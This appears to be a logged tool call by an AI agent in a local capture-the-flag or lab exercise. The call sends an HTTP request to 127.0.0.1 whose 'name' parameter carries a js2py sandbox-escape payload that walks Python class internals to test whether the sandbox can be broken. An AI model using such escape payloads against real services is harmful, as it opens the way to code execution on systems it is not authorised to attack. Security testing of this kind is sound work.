# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, success if response differs from TypeError (different error or flag); failure if same TypeError means js2py not used or sandbox prevents Python access","directly_call_identifier":"js2py_python_escape_payload","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","keyword":"XSS","method":"GET","query-params":"name=Object.getOwnPropertyNames({}).__getattribute__(\"__class__\").__base__.__subclasses__()","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32801/page"},"next_movements":[{"id":"try_js2py_python_escape","op":"doing"}]}
```

